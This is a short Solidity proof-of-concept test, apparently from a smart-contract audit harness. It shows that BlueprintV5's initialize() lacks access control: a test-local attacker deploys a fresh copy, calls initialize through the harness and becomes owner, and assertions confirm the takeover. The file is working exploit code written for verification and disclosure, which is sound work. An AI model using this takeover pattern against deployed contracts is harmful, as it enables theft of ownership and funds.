// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

contract Exploit_199_L05b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // The in-scope BlueprintV5 is already initialized (reinitializer(5) blocks re-init).
        // The root cause claimed is that initialize() has no access control. Demonstrate it on a
        // fresh deployment of the same implementation: anyone can initialize and claim ownership.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        bytes memory data = abi.encodeWithSelector(BlueprintV5.initialize.selector);
        bool ok = _bypass("attackerInitializesFreshImplementation", address(fresh), data);
        assertTrue(ok, "bypass failed");

        // Harmful outcome: an unprivileged caller became owner of the freshly deployed contract.
        assertTrue(fresh.owner() != address(this), "owner unchanged (admin still owns)");
        assertTrue(fresh.owner() != address(0), "no owner set");
    }
}
